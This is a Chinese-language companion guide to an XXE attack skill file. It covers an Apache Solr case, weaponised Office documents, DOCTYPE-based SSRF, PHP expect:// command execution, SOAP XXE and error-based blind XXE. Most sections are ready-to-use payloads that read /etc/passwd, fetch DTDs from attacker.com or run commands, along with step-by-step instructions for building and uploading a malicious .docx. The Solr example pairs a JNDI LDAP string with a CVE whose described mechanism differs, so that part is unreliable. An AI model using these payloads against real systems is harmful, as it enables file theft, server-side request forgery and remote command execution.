# XXE — 扩展场景与实战案例

> [SKILL.md](./SKILL.md) 的配套文档。包含更多 CVE 案例研究与利用技术。

---

## 1. CVE 案例：Apache Solr XXE + RCE（CVE-2017-12629）

Apache Solr 的 Config API 接受启用外部实体处理的 XML，而 Velocity Response Writer 允许模板注入：

**用于文件读取的 XXE**：
```
GET /solr/CORE/select?q=xxx&wt=xml&defType=edismax&echoParams=all&fl=id,name&sort=${jndi:ldap://attacker/x}
```

**XXE + RCE 组合链**：
1. 使用 XXE 读取 Solr 配置并识别可用的 core
2. 使用 Config API 注册一个新的 VelocityResponseWriter，并设置 `solr.resource.loader.enabled=true`
3. 使用 `Runtime.exec()` 执行 Velocity 模板

---

## 2. Office 文档 XXE — 分步指南

OOXML 文件（`.docx`、`.xlsx`、`.pptx`）是包含 XML 的 ZIP 归档：

```bash
# Step 1: Create a legitimate .docx
# Step 2: Extract
mkdir extracted && cd extracted
unzip ../document.docx

# Step 3: Inject XXE into word/document.xml
# Add after <?xml version="1.0"...?>:
# <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
# Then replace a text element with &xxe;

# Step 4: Also try [Content_Types].xml:
# <!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://attacker.com/notify">]>

# Step 5: Repackage
zip -r ../malicious.docx .

# Step 6: Upload to target application
# If the app parses the XML → XXE triggers
```

**常见目标**：文档预览、导入功能、文件转换服务。

---

## 3. 基于 DOCTYPE 的 SSRF

即使应用程序不回显实体值，`DOCTYPE`（带 `PUBLIC` 或 `SYSTEM`）也会触发 HTTP 请求：

```xml
<!DOCTYPE foo PUBLIC "-//attacker//DTD//EN" "http://attacker.com/notify">
<root>normal content</root>
```

XML 解析器会从 `attacker.com` 获取 DTD — 即使没有实体回显也能确认 SSRF。

---

## 4. 通过 XXE 使用 PHP expect:// 协议

当 PHP 安装了 `expect` 扩展时：

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "expect://id">]>
<root>&xxe;</root>
```

`expect://` 包装器会执行命令并返回输出。这种情况少见，但一旦可用就危害极大。

**检查可用性**：`phpinfo()` → 在已加载扩展中寻找 "expect"。

---

## 5. SOAP Web 服务中的 XXE

SOAP 端点按设计会解析 XML — 务必测试 XXE：

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <getUser><id>&xxe;</id></getUser>
  </soap:Body>
</soap:Envelope>
```

还应测试 `SOAPAction` 请求头与 WSDL 导入端点。

---

## 6. 通过错误消息实施盲 XXE

当 OOB HTTP 外带被阻断时，可使用基于报错的外带方式：

```xml
<!-- Hosted at attacker.com/error.dtd: -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

解析器会尝试打开 `file:///nonexistent/root:x:0:0:...` → 错误消息中包含文件内容。
